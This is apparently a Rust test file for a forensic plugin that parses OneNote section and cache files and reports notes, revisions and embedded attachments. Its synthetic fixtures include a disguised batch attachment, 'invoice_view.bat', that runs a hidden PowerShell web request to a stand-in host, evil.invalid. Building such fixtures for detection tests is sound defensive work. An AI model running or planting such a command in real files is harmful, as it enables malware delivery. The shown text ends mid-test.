use martyrdom_onenote_artifacts::{
    CollectingSink, InputMessage, ParserConfig, PluginError,
    onestore::{
        FND_FILE_DATA_STORE_LIST_REF, FND_FILE_DATA_STORE_OBJECT_REF,
        FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT, FND_OBJECT_DECLARATION2_REF_COUNT,
        FND_OBJECT_GROUP_LIST_REF, FND_OBJECT_SPACE_MANIFEST_LIST_REF,
        FND_OBJECT_SPACE_MANIFEST_LIST_START, FND_OBJECT_SPACE_MANIFEST_ROOT,
        FND_REVISION_MANIFEST_END, FND_REVISION_MANIFEST_LIST_REF,
        FND_REVISION_MANIFEST_LIST_START, FND_REVISION_MANIFEST_START6,
        FND_REVISION_ROLE_DECLARATION, FileChunkReference, GUID_FILE_TYPE_SECTION,
        GUID_FILE_TYPE_TOC, JCID_EMBEDDED_FILE_NODE, JCID_OUTLINE_ELEMENT_NODE, JCID_PAGE_METADATA,
        JCID_PAGE_NODE, JCID_READ_ONLY_AUTHOR, JCID_TITLE_NODE, PRID_AUTHOR_OID,
        PRID_AUTHOR_STRING, PRID_CACHED_TITLE_STRING, PRID_CREATION_TIME_STAMP_TIME32,
        PRID_ELEMENT_CHILD_NODES, PRID_EMBEDDED_FILE_CONTAINER, PRID_EMBEDDED_FILE_NAME,
        PRID_LAST_MODIFIED_TIME_STAMP, PRID_LAST_MODIFIED_TIME_TIME32, PRID_RICH_EDIT_TEXT_ASCII,
        PRID_RICH_EDIT_TEXT_UNICODE, PRID_SOURCE_FILEPATH, PRID_TITLE_OID,
        build_file_data_store_object, build_file_node, build_file_node_list_fragment,
        build_object_space_prop_set, build_onestore_header, encode_prop_ascii, encode_prop_utf16le,
        encode_string_in_storage_buffer, format_guid, parse_header,
    },
    parse_input,
};
use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};
use std::{
    fs,
    io::Write,
    process::{Command, Stdio},
    sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    },
};
use tempfile::tempdir;

fn run_worker(messages: &[Value]) -> (Vec<Value>, String, String) {
    let mut child = Command::new(env!("CARGO_BIN_EXE_martyrdom-onenote-artifacts"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    {
        let stdin = child.stdin.as_mut().unwrap();
        for m in messages {
            serde_json::to_writer(&mut *stdin, m).unwrap();
            stdin.write_all(b"\n").unwrap();
        }
    }
    let output = child.wait_with_output().unwrap();
    let stderr = String::from_utf8_lossy(&output.stderr).into_owned();
    assert!(output.status.success(), "stderr: {stderr}");
    let stdout = String::from_utf8(output.stdout).unwrap();
    let frames = stdout
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect();
    (frames, stdout, stderr)
}

struct ImageBuilder {
    buf: Vec<u8>,
}

impl ImageBuilder {
    fn new() -> Self {
        Self {
            buf: vec![0u8; 1024],
        }
    }

    fn append_chunk(&mut self, bytes: &[u8]) -> FileChunkReference {
        // Align to 8 bytes for neatness.
        while !self.buf.len().is_multiple_of(8) {
            self.buf.push(0);
        }
        let stp = self.buf.len() as u64;
        self.buf.extend_from_slice(bytes);
        FileChunkReference {
            stp,
            cb: bytes.len() as u64,
        }
    }

    fn finalize_header(
        mut self,
        guid_file_type: [u8; 16],
        guid_file: [u8; 16],
        root_fcr: FileChunkReference,
    ) -> Vec<u8> {
        let len = self.buf.len() as u64;
        let hdr = build_onestore_header(guid_file_type, guid_file, root_fcr, len);
        self.buf[..1024].copy_from_slice(&hdr);
        self.buf
    }
}

fn build_obj_decl2(oid: u32, jcid: u32, blob_fcr: FileChunkReference) -> Vec<u8> {
    let mut payload = Vec::with_capacity(10);
    payload.extend_from_slice(&oid.to_le_bytes());
    payload.extend_from_slice(&jcid.to_le_bytes());
    payload.push(0x01); // fHasOidReferences
    payload.push(0x01); // cRef
    build_file_node(
        FND_OBJECT_DECLARATION2_REF_COUNT,
        1,
        Some(blob_fcr),
        &payload,
    )
}

fn build_file_data3_decl(oid: u32, file_data_ref: &str, ext: &str) -> Vec<u8> {
    let mut payload = Vec::new();
    payload.extend_from_slice(&oid.to_le_bytes());
    payload.extend_from_slice(&0x0001_0001u32.to_le_bytes()); // binary container JCID
    payload.push(0x01); // cRef
    payload.extend_from_slice(&encode_string_in_storage_buffer(file_data_ref));
    payload.extend_from_slice(&encode_string_in_storage_buffer(ext));
    build_file_node(FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT, 0, None, &payload)
}

fn build_rev_start6(rid_guid: [u8; 16], rid_n: u32, role: u32) -> Vec<u8> {
    let mut payload = Vec::with_capacity(46);
    payload.extend_from_slice(&rid_guid);
    payload.extend_from_slice(&rid_n.to_le_bytes());
    payload.extend_from_slice(&[0u8; 20]); // ridDependent = zero
    payload.extend_from_slice(&role.to_le_bytes());
    payload.extend_from_slice(&0u16.to_le_bytes()); // odcsDefault
    build_file_node(FND_REVISION_MANIFEST_START6, 0, None, &payload)
}

fn build_rich_synthetic_section() -> (Vec<u8>, [u8; 16], Vec<u8>, Vec<u8>) {
    let section_guid: [u8; 16] = [
        0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF,
        0x01,
    ];
    let os_guid: [u8; 16] = [
        0xA1, 0xA2, 0xA3, 0xA4, 0xB1, 0xB2, 0xC1, 0xC2, 0xD1, 0xD2, 0xE1, 0xE2, 0xE3, 0xE4, 0xE5,
        0xE6,
    ];
    let pdf_guid: [u8; 16] = [
        0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E, 0x0F,
        0x10,
    ];
    let script_guid: [u8; 16] = [
        0x21, 0x22, 0x23, 0x24, 0x25, 0x26, 0x27, 0x28, 0x29, 0x2A, 0x2B, 0x2C, 0x2D, 0x2E, 0x2F,
        0x30,
    ];

    let pdf_payload = b"%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n".to_vec();
    let script_payload =
        b"@echo off\r\npowershell -nop -w hidden -c \"Invoke-WebRequest http://evil.invalid\"\r\n"
            .to_vec();

    let mut img = ImageBuilder::new();

    // --- Embedded FileDataStoreObjects ---
    let pdf_fds_fcr = img.append_chunk(&build_file_data_store_object(&pdf_payload));
    let script_fds_fcr = img.append_chunk(&build_file_data_store_object(&script_payload));

    let mut fds_nodes = Vec::new();
    fds_nodes.extend_from_slice(&build_file_node(
        FND_FILE_DATA_STORE_OBJECT_REF,
        1,
        Some(pdf_fds_fcr),
        &pdf_guid,
    ));
    fds_nodes.extend_from_slice(&build_file_node(
        FND_FILE_DATA_STORE_OBJECT_REF,
        1,
        Some(script_fds_fcr),
        &script_guid,
    ));
    let fds_list_fcr = img.append_chunk(&build_file_node_list_fragment(0x20, 0, &fds_nodes, None));

    // --- Revision 0 (historical/older revision with UTF-16LE + ASCII runs, TitleNode, Author OID) ---
    // Time32: 2026-01-10T08:00:00Z -> unix 1768032000 -> time32 = 1768032000 - 315532800 = 1452499200
    let rev0_created_time32: u32 = 1_452_499_200;
    // Time32: 2026-01-10T09:15:00Z -> time32 = 1452503700
    let rev0_modified_time32: u32 = 1_452_503_700;

    let rev0_author_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[(PRID_AUTHOR_STRING, encode_prop_utf16le("Alice Analyst"))],
    ));
    let rev0_title_oe_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[(
            PRID_RICH_EDIT_TEXT_UNICODE,
            encode_prop_utf16le("Incident Response Notes"),
        )],
    ));
    let rev0_title_node_blob = img.append_chunk(&build_object_space_prop_set(
        &[0x0001_0002],
        &[(PRID_ELEMENT_CHILD_NODES, 1u32.to_le_bytes().to_vec())],
    ));
    let rev0_page_blob = img.append_chunk(&build_object_space_prop_set(
        &[0x0001_0003, 0x0001_0001],
        &[
            (PRID_TITLE_OID, vec![]),
            (PRID_AUTHOR_OID, vec![]),
            (
                PRID_CREATION_TIME_STAMP_TIME32,
                rev0_created_time32.to_le_bytes().to_vec(),
            ),
            (
                PRID_LAST_MODIFIED_TIME_TIME32,
                rev0_modified_time32.to_le_bytes().to_vec(),
            ),
        ],
    ));
    let rev0_body_oe_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[
            (
                PRID_RICH_EDIT_TEXT_UNICODE,
                encode_prop_utf16le("Initial draft: suspicious credentials found."),
            ),
            (
                PRID_RICH_EDIT_TEXT_ASCII,
                encode_prop_ascii("ASCII-run: temp_password_2026"),
            ),
        ],
    ));

    let mut rev0_group_nodes = Vec::new();
    rev0_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0001_0001,
        JCID_READ_ONLY_AUTHOR,
        rev0_author_blob,
    ));
    rev0_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0001_0002,
        JCID_OUTLINE_ELEMENT_NODE,
        rev0_title_oe_blob,
    ));
    rev0_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0001_0003,
        JCID_TITLE_NODE,
        rev0_title_node_blob,
    ));
    rev0_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0001_0004,
        JCID_PAGE_NODE,
        rev0_page_blob,
    ));
    rev0_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0001_0005,
        JCID_OUTLINE_ELEMENT_NODE,
        rev0_body_oe_blob,
    ));
    let rev0_group_fcr =
        img.append_chunk(&build_file_node_list_fragment(0x30, 0, &rev0_group_nodes, None));

    // --- Revision 1 (current active revision with FILETIME timestamp + embedded PDF & script) ---
    // FILETIME for 2026-01-12T14:30:00Z (unix 1768228200)
    let rev1_mod_ft: u64 = 116_444_736_000_000_000 + 1_768_228_200u64 * 10_000_000;

    let rev1_meta_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[
            (
                PRID_CACHED_TITLE_STRING,
                encode_prop_utf16le("Incident Response Notes (Final)"),
            ),
            (PRID_AUTHOR_STRING, encode_prop_utf16le("Bob Investigator")),
            (
                PRID_LAST_MODIFIED_TIME_STAMP,
                rev1_mod_ft.to_le_bytes().to_vec(),
            ),
        ],
    ));
    let rev1_body_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[(
            PRID_RICH_EDIT_TEXT_UNICODE,
            encode_prop_utf16le("Final sanitized summary attached below."),
        )],
    ));
    let rev1_emb_pdf_blob = img.append_chunk(&build_object_space_prop_set(
        &[0x0002_0010],
        &[
            (
                PRID_EMBEDDED_FILE_NAME,
                encode_prop_utf16le("quarterly_report.pdf"),
            ),
            (
                PRID_SOURCE_FILEPATH,
                encode_prop_utf16le(r"C:\Users\alice\Documents\quarterly_report.pdf"),
            ),
            (PRID_EMBEDDED_FILE_CONTAINER, vec![]),
        ],
    ));
    let rev1_emb_script_blob = img.append_chunk(&build_object_space_prop_set(
        &[0x0002_0011],
        &[
            (
                PRID_EMBEDDED_FILE_NAME,
                encode_prop_utf16le("invoice_view.bat"),
            ),
            (PRID_EMBEDDED_FILE_CONTAINER, vec![]),
        ],
    ));

    let mut rev1_group_nodes = Vec::new();
    rev1_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0002_0001,
        JCID_PAGE_METADATA,
        rev1_meta_blob,
    ));
    rev1_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0002_0002,
        JCID_OUTLINE_ELEMENT_NODE,
        rev1_body_blob,
    ));
    rev1_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0002_0003,
        JCID_EMBEDDED_FILE_NODE,
        rev1_emb_pdf_blob,
    ));
    rev1_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0002_0004,
        JCID_EMBEDDED_FILE_NODE,
        rev1_emb_script_blob,
    ));
    rev1_group_nodes.extend_from_slice(&build_file_data3_decl(
        0x0002_0010,
        &format!("<ifndf>{}", format_guid(&pdf_guid)),
        ".pdf",
    ));
    rev1_group_nodes.extend_from_slice(&build_file_data3_decl(
        0x0002_0011,
        &format!("<ifndf>{}", format_guid(&script_guid)),
        ".bat",
    ));
    let rev1_group_fcr =
        img.append_chunk(&build_file_node_list_fragment(0x31, 0, &rev1_group_nodes, None));

    // --- Revision 2 (explicitly deleted / recycle-bin revision: role = 4) ---
    let rev2_rid_guid: [u8; 16] = [0x99u8; 16];
    let rev2_body_blob = img.append_chunk(&build_object_space_prop_set(
        &[],
        &[(
            PRID_RICH_EDIT_TEXT_UNICODE,
            encode_prop_utf16le("Deleted recycle-bin fragment: do not publish."),
        )],
    ));
    let mut rev2_group_nodes = Vec::new();
    rev2_group_nodes.extend_from_slice(&build_obj_decl2(
        0x0003_0001,
        JCID_OUTLINE_ELEMENT_NODE,
        rev2_body_blob,
    ));
    let rev2_group_fcr =
        img.append_chunk(&build_file_node_list_fragment(0x32, 0, &rev2_group_nodes, None));

    // --- RevisionManifestList split across a 2-fragment chain! ---
    // Fragment 2 (tail): Revision 1 + Revision 2 + RevisionRoleDeclaration(role=4)
    let mut rev_list_frag2_nodes = Vec::new();
    rev_list_frag2_nodes.extend_from_slice(&build_rev_start6([0x52u8; 16], 2, 1));
    rev_list_frag2_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_GROUP_LIST_REF,
        2,
        Some(rev1_group_fcr),
        &[0u8; 20],
    ));
    rev_list_frag2_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_MANIFEST_END,
        0,
        None,
        &[],
    ));

    rev_list_frag2_nodes.extend_from_slice(&build_rev_start6(rev2_rid_guid, 3, 1));
    rev_list_frag2_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_GROUP_LIST_REF,
        2,
        Some(rev2_group_fcr),
        &[0u8; 20],
    ));
    rev_list_frag2_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_MANIFEST_END,
        0,
        None,
        &[],
    ));
    // Mark Revision 2 as role=4 (deleted / recycle bin) via RevisionRoleDeclarationFND.
    let mut role_decl = Vec::with_capacity(24);
    role_decl.extend_from_slice(&rev2_rid_guid);
    role_decl.extend_from_slice(&3u32.to_le_bytes());
    role_decl.extend_from_slice(&4u32.to_le_bytes());
    rev_list_frag2_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_ROLE_DECLARATION,
        0,
        None,
        &role_decl,
    ));
    let rev_list_frag2_fcr = img.append_chunk(&build_file_node_list_fragment(
        0x40,
        1,
        &rev_list_frag2_nodes,
        None,
    ));

    // Fragment 1 (head): RevisionManifestListStart + Revision 0 -> chains to Fragment 2!
    let mut rev_list_frag1_nodes = Vec::new();
    let mut rml_start = Vec::with_capacity(24);
    rml_start.extend_from_slice(&os_guid);
    rml_start.extend_from_slice(&1u32.to_le_bytes());
    rml_start.extend_from_slice(&0u32.to_le_bytes());
    rev_list_frag1_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_MANIFEST_LIST_START,
        0,
        None,
        &rml_start,
    ));
    rev_list_frag1_nodes.extend_from_slice(&build_rev_start6([0x51u8; 16], 1, 1));
    rev_list_frag1_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_GROUP_LIST_REF,
        2,
        Some(rev0_group_fcr),
        &[0u8; 20],
    ));
    rev_list_frag1_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_MANIFEST_END,
        0,
        None,
        &[],
    ));
    let rev_list_frag1_fcr = img.append_chunk(&build_file_node_list_fragment(
        0x40,
        0,
        &rev_list_frag1_nodes,
        Some(rev_list_frag2_fcr),
    ));

    // --- ObjectSpaceManifestList ---
    let mut os_nodes = Vec::new();
    let mut os_ext_guid = Vec::with_capacity(20);
    os_ext_guid.extend_from_slice(&os_guid);
    os_ext_guid.extend_from_slice(&1u32.to_le_bytes());
    os_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_SPACE_MANIFEST_LIST_START,
        0,
        None,
        &os_ext_guid,
    ));
    os_nodes.extend_from_slice(&build_file_node(
        FND_REVISION_MANIFEST_LIST_REF,
        2,
        Some(rev_list_frag1_fcr),
        &[],
    ));
    let os_list_fcr = img.append_chunk(&build_file_node_list_fragment(0x18, 0, &os_nodes, None));

    // --- Root FileNodeList ---
    let mut root_nodes = Vec::new();
    root_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_SPACE_MANIFEST_ROOT,
        0,
        None,
        &os_ext_guid,
    ));
    root_nodes.extend_from_slice(&build_file_node(
        FND_OBJECT_SPACE_MANIFEST_LIST_REF,
        2,
        Some(os_list_fcr),
        &os_ext_guid,
    ));
    root_nodes.extend_from_slice(&build_file_node(
        FND_FILE_DATA_STORE_LIST_REF,
        2,
        Some(fds_list_fcr),
        &[],
    ));
    let root_fcr = img.append_chunk(&build_file_node_list_fragment(0x10, 0, &root_nodes, None));

    let bytes = img.finalize_header(GUID_FILE_TYPE_SECTION, section_guid, root_fcr);
    (bytes, section_guid, pdf_payload, script_payload)
}

#[test]
fn full_ms_onestore_section_revisions_and_embedded_protocol_roundtrip() {
    let dir = tempdir().unwrap();
    let (section_bytes, section_guid, pdf_payload, script_payload) = build_rich_synthetic_section();

    // Verify header parser fields directly too.
    let hdr = parse_header(&section_bytes).unwrap();
    assert_eq!(hdr.guid_file, section_guid);
    assert_eq!(hdr.ffv_last_code_that_wrote_to_this_file, 0x0000_002A);
    assert_eq!(hdr.cb_expected_file_length, section_bytes.len() as u64);

    let one_path = dir.path().join("Incident.one");
    fs::write(&one_path, &section_bytes).unwrap();

    let (frames, _stdout, stderr) = run_worker(&[
        json!({
            "type": "start",
            "protocol": "martyrdom.plugin/v1",
            "run_id": "run-1",
            "config": {}
        }),
        json!({
            "type": "input",
            "input_id": "in-1",
            "staged_path": one_path,
            "metadata": {
                "source_path": r"C:\Users\alice\Documents\OneNote Notebooks\Case\Incident.one"
            }
        }),
        json!({"type": "finish"}),
    ]);
    assert!(stderr.is_empty(), "unexpected stderr: {stderr}");

    assert_eq!(frames[0]["type"], "ready");
    assert_eq!(frames[0]["plugin_version"], "0.1.0");

    let artifacts: Vec<&Value> = frames
        .iter()
        .filter(|f| f["type"] == "artifact")
        .map(|f| &f["artifact"])
        .collect();
    let notes: Vec<&&Value> = artifacts
        .iter()
        .filter(|a| a["type"] == "office.onenote_note")
        .collect();
    let embedded: Vec<&&Value> = artifacts
        .iter()
        .filter(|a| a["type"] == "office.onenote_embedded")
        .collect();

    assert_eq!(notes.len(), 3, "expected rev0 (historical), rev1 (current), rev2 (deleted)");
    assert_eq!(embedded.len(), 2, "expected PDF and BAT embedded files");

    let expected_section_guid = format_guid(&section_guid);
    let expected_outer_sha = hex::encode(Sha256::digest(&section_bytes));

    // Revision 0: historical older draft with UTF-16LE + ASCII runs, TitleNode, Author OID, Time32
    let r0 = notes[0];
    assert_eq!(r0["category"], "documents");
    assert_eq!(r0["sensitivity"], "private");
    assert_eq!(r0["attributes"]["revision_index"], 0);
    assert_eq!(r0["attributes"]["is_historical_revision"], true);
    assert_eq!(r0["attributes"]["title"], "Incident Response Notes");
    assert_eq!(r0["attributes"]["author"], "Alice Analyst");
    assert_eq!(r0["attributes"]["created_at"], "2026-01-10T08:00:00Z");
    assert_eq!(r0["attributes"]["modified_at"], "2026-01-10T09:15:00Z");
    assert_eq!(r0["timestamp"], "2026-01-10T09:15:00Z");
    assert_eq!(r0["attributes"]["section_guid"], expected_section_guid);
    let r0_text = r0["attributes"]["text"].as_str().unwrap();
    assert!(r0_text.contains("Initial draft: suspicious credentials found."));
    assert!(r0_text.contains("ASCII-run: temp_password_2026"));
    assert_eq!(
        r0["attributes"]["text_encodings"],
        json!(["utf-16le", "ascii"])
    );
    assert_eq!(r0["provenance"]["parser"], "org.martyrdom.office.onenote");
    assert_eq!(r0["provenance"]["sha256"], expected_outer_sha);

    // Revision 1: active current revision with FILETIME timestamp
    let r1 = notes[1];
    assert_eq!(r1["attributes"]["revision_index"], 1);
    assert_eq!(r1["attributes"]["is_historical_revision"], false);
    assert_eq!(r1["attributes"]["title"], "Incident Response Notes (Final)");
    assert_eq!(r1["attributes"]["author"], "Bob Investigator");
    assert_eq!(r1["attributes"]["modified_at"], "2026-01-12T14:30:00Z");
    assert_eq!(
        r1["attributes"]["text"],
        "Final sanitized summary attached below."
    );

    // Revision 2: deleted / recycle bin revision (role = 4 -> is_historical_revision = true)
    let r2 = notes[2];
    assert_eq!(r2["attributes"]["revision_index"], 2);
    assert_eq!(r2["attributes"]["is_historical_revision"], true);
    assert_eq!(r2["attributes"]["revision_role"], 4);
    assert_eq!(
        r2["attributes"]["text"],
        "Deleted recycle-bin fragment: do not publish."
    );

    // Embedded 0: PDF attachment
    let pdf = embedded[0];
    assert_eq!(pdf["category"], "documents");
    assert_eq!(pdf["sensitivity"], "private");
    assert_eq!(pdf["attributes"]["filename"], "quarterly_report.pdf");
    assert_eq!(pdf["attributes"]["extension"], ".pdf");
    assert_eq!(
        pdf["attributes"]["source_filepath"],
        r"C:\Users\alice\Documents\quarterly_report.pdf"
    );
    assert_eq!(pdf["attributes"]["detected_type"], "application/pdf");
    assert_eq!(pdf["attributes"]["size"], pdf_payload.len() as u64);
    assert_eq!(
        pdf["attributes"]["sha256"],
        hex::encode(Sha256::digest(&pdf_payload))
    );
    assert_eq!(pdf["attributes"]["is_executable_or_script"], false);
    assert!(pdf["attributes"]["offset"].as_u64().unwrap() >= 1024);

    // Embedded 1: Malicious BAT/PowerShell attachment
    let bat = embedded[1];
    assert_eq!(bat["attributes"]["filename"], "invoice_view.bat");
    assert_eq!(bat["attributes"]["extension"], ".bat");
    assert_eq!(bat["attributes"]["detected_type"], "text/x-script");
    assert_eq!(bat["attributes"]["size"], script_payload.len() as u64);
    assert_eq!(
        bat["attributes"]["sha256"],
        hex::encode(Sha256::digest(&script_payload))
    );
    assert_eq!(bat["attributes"]["is_executable_or_script"], true);

    let complete = frames.iter().find(|f| f["type"] == "complete").unwrap();
    assert_eq!(complete["stats"]["artifacts"], 5);
    assert_eq!(complete["stats"]["notes"], 3);
    assert_eq!(complete["stats"]["embedded"], 2);
    assert_eq!(complete["stats"]["cancelled"], false);
}

#[test]
fn offline_cache_standalone_file_data_store_object_and_fragment() {
    let dir = tempdir().unwrap();

    // 1. Standalone FileDataStoreObject containing a synthetic PE/MZ payload in OneNoteOfflineCache_Files.
    let mut pe_payload = vec![0u8; 0x80];
    pe_payload[0..2].copy_from_slice(b"MZ");
    pe_payload[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    pe_payload[0x40..0x44].copy_from_slice(b"PE\0\0");
    let fds_blob = build_file_data_store_object(&pe_payload);
    let cache_blob_path = dir.path().join("{AAAA-BBBB}.bin");
    fs::write(&cache_blob_path, &fds_blob).unwrap();

    // 2. Standalone FileNodeListFragment in .onebin cache file.
    let prop_blob = build_object_space_prop_set(
        &[],
        &[(
            PRID_RICH_EDIT_TEXT_UNICODE,
            encode_prop_utf16le("Recovered from OneNote offline cache fragment"),
        )],
    );
    // Build a fragment whose ObjectDeclaration2 points to the prop_blob appended right after the fragment.
    // First compute fragment size with a dummy FCR (since StpFormat=0, CbFormat=0 is fixed 12 bytes).
    let dummy_node = build_obj_decl2(
        0x0001_0001,
        JCID_OUTLINE_ELEMENT_NODE,
        FileChunkReference { stp: 0, cb: 0 },
    );
    let dummy_frag = build_file_node_list_fragment(0x10, 0, &dummy_node, None);
    let prop_offset = dummy_frag.len() as u64;
    let real_node = build_obj_decl2(
        0x0001_0001,
        JCID_OUTLINE_ELEMENT_NODE,
        FileChunkReference {
            stp: prop_offset,
            cb: prop_blob.len() as u64,
        },
    );
    let mut onebin_bytes = build_file_node_list_fragment(0x10, 0, &real_node, None);
    assert_eq!(onebin_bytes.len() as u64, prop_offset);
    onebin_bytes.extend_from_slice(&prop_blob);
    let onebin_path = dir.path().join("cache_chunk.onebin");
    fs::write(&onebin_path, &onebin_bytes).unwrap();

    let (frames, _, _) = run_worker(&[
        json!({
            "type": "start",
            "protocol": "martyrdom.plugin/v1",
            "run_id": "run-cache",
            "config": {}
        }),
        json!({
            "type": "input",
            "input_id": "cache-1",
            "staged_path": cache_blob_path,
            "metadata": {
                "source_path": r"C:\Users\alice\AppData\Local\Microsoft\OneNote\16.0\OneNoteOfflineCache_Files\{AAAA-BBBB}.bin"
            }
        }),
        json!({
            "type": "input",
            "input_id": "cache-2",
            "staged_path": onebin_path,
            "metadata": {
                "source_path": r"C:\Users\alice\AppData\Local\Microsoft\OneNote\16.0\cache\cache_chunk.onebin"
            }
        }),
        json!({"type": "finish"}),
    ]);

    let cache1_art = frames
        .iter()
        .find(|f| f["type"] == "artifact" && f["input_id"] == "cache-1")
        .unwrap();
    assert_eq!(cache1_art["artifact"]["type"], "office.onenote_embedded");
    assert_eq!(
        cache1_art["artifact"]["attributes"]["detected_type"],
        "application/vnd.microsoft.portable-executable"
    );
    assert_eq!(
        cache1_art["artifact"]["attributes"]["is_executable_or_script"],
        true
    );
    assert_eq!(
        cache1_art["artifact"]["attributes"]["sha256"],
        hex::encode(Sha256::digest(&pe_payload))
    );

    let cache2_art = frames
        .iter()
        .find(|f| f["type"] == "artifact" && f["input_id"] == "cache-2")
        .unwrap();
    assert_eq!(cache2_art["artifact"]["type"], "office.onenote_note");
    assert_eq!(
        cache2_art["artifact"]["attributes"]["text"],
        "Recovered from OneNote offline cache fragment"
    );
}

#[test]
fn accepts_valid_onetoc2_header() {
    let mut img = ImageBuilder::new();
    let root_fcr = img.append_chunk(&build_file_node_list_fragment(0x10, 0, &[], None));
    let toc_bytes = img.finalize_header(GUID_FILE_TYPE_TOC, [0x42u8; 16], root_fcr);

    let dir = tempdir().unwrap();
    let path = dir.path().join("Open Notebook.onetoc2");
    fs::write(&path, &toc_bytes).unwrap();

    let mut meta = Map::new();
    meta.insert(
        "source_path".into(),
        json!(r"C:\Users\alice\Documents\OneNote Notebooks\Case\Open Notebook.onetoc2"),
    );
    let input = InputMessage {
        input_id: "toc-1".into(),
        object_id: None,
        staged_path: path,
        companions: vec![],
        metadata: meta,
    };
    let mut sink = CollectingSink::default();
    let stats = parse_input(
        &input,
        &ParserConfig::default(),
        Arc::new(AtomicBool::new(false)),
        &mut sink,
    )
    .unwrap();
    assert_eq!(stats.artifacts, 0);
    assert_eq!(stats.bytes_read, toc_bytes.len() as u64);
}

#[test]
fn rejects_cyclic_fragment_chain() {
    let dir = tempdir().unwrap();
    // Fragment at offset 1024 whose nextFragment points right back to offset 1024!
    let mut img = ImageBuilder::new();
    let self_fcr = FileChunkReference { stp: 1024, cb: 40 };
    let cyclic_frag = build_file_node_list_fragment(0x10, 0, &[], Some(self_fcr));
    assert_eq!(cyclic_frag.len(), 40);
    let root_fcr = img.append_chunk(&cyclic_frag);
    assert_eq!(root_fcr.stp, 1024);
    let bytes = img.finalize_header(GUID_FILE_TYPE_SECTION, [0x10u8; 16], root_fcr);

    let path = dir.path().join("cyclic.one");
    fs::write(&path, &bytes).unwrap();

    let (frames, _, _) = run_worker(&[
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r-cyc", "config": {}}),
        json!({
            "type": "input",
            "input_id": "cyc-1",
            "staged_path": path,
            "metadata": {"source_path": "notebooks/cyclic.one"}
        }),
        json!({"type": "finish"}),
    ]);

    let err = frames.iter().find(|f| f["type"] == "error").unwrap();
    assert_eq!(err["code"], "CYCLE_DETECTED");
    assert_eq!(err["input_id"], "cyc-1");
}

#[test]
fn rejects_corrupt_header_fragment_footer_and_truncation() {
    let dir = tempdir().unwrap();

    // 1. Truncated file (< 1024 bytes)
    let trunc_path = dir.path().join("trunc.one");
    fs::write(&trunc_path, vec![0u8; 128]).unwrap();

    // 2. Corrupt header GUID
    let mut bad_hdr = vec![0u8; 1024];
    bad_hdr[0..16].copy_from_slice(&GUID_FILE_TYPE_SECTION);
    bad_hdr[0x30..0x40].copy_from_slice(&[0xDE; 16]); // wrong guidFileFormat
    let bad_hdr_path = dir.path().join("bad_hdr.one");
    fs::write(&bad_hdr_path, &bad_hdr).unwrap();

    // 3. Corrupt FileNodeListFragment header magic
    let mut img_bad_frag = ImageBuilder::new();
    let mut frag = build_file_node_list_fragment(0x10, 0, &[], None);
    frag[0] ^= 0xFF;
    let fcr = img_bad_frag.append_chunk(&frag);
    let bad_frag_bytes = img_bad_frag.finalize_header(GUID_FILE_TYPE_SECTION, [1u8; 16], fcr);
    let bad_frag_path = dir.path().join("bad_frag.one");
    fs::write(&bad_frag_path, &bad_frag_bytes).unwrap();

    // 4. Corrupt FileNodeListFragment footer magic
    let mut img_bad_foot = ImageBuilder::new();
    let mut frag2 = build_file_node_list_fragment(0x10, 0, &[], None);
    let last = frag2.len() - 1;
    frag2[last] ^= 0xFF;
    let fcr2 = img_bad_foot.append_chunk(&frag2);
    let bad_foot_bytes = img_bad_foot.finalize_header(GUID_FILE_TYPE_SECTION, [2u8; 16], fcr2);
    let bad_foot_path = dir.path().join("bad_foot.one");
    fs::write(&bad_foot_path, &bad_foot_bytes).unwrap();

    // 5. Corrupt FileDataStoreObject footer GUID in cache blob
    let mut bad_fds = build_file_data_store_object(b"%PDF-1.4\nhello");
    let fds_last = bad_fds.len() - 1;
    bad_fds[fds_last] ^= 0xFF;
    let bad_fds_path = dir.path().join("bad_fds.bin");
    fs::write(&bad_fds_path, &bad_fds).unwrap();

    let (frames, _, _) = run_worker(&[
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r-bad", "config": {}}),
        json!({"type": "input", "input_id": "i1", "staged_path": trunc_path, "metadata": {"source_path": "a/trunc.one"}}),
        json!({"type": "input", "input_id": "i2", "staged_path": bad_hdr_path, "metadata": {"source_path": "a/bad_hdr.one"}}),
        json!({"type": "input", "input_id": "i3", "staged_path": bad_frag_path, "metadata": {"source_path": "a/bad_frag.one"}}),
